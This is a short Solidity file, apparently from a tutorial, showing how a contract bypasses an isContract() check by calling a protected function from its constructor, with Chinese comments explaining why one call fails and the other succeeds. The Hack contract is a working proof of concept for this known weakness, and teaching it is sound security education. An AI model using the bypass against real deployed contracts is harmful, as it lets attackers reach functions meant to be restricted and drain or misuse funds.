// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "./Vulnerable.sol";

contract FailedAttack {
    // 尝试去调用 Target.protected 将会失败
    // 相当于通过这个合约去调用Target合约
    function pwn(address _target) external {
        // 这会失败
        Target(_target).protected();
    }
}

contract Hack {
    bool public isContract;
    address public addr;
    bool public attack_success;

    // 当合约在创建的过程中，当前代码的大小(extcodesize)为0
    // 这会绕过 isContract() 的检查
    constructor(address _target) {
        isContract = Target(_target).isContract(address(this));
        addr = address(this);
        // 这会成功
        Target(_target).protected();
        // 绕过检查后可以继续写更多恶意攻击的代码，在合约构造的过程就发起攻击
        attack_success = true;
    }
}
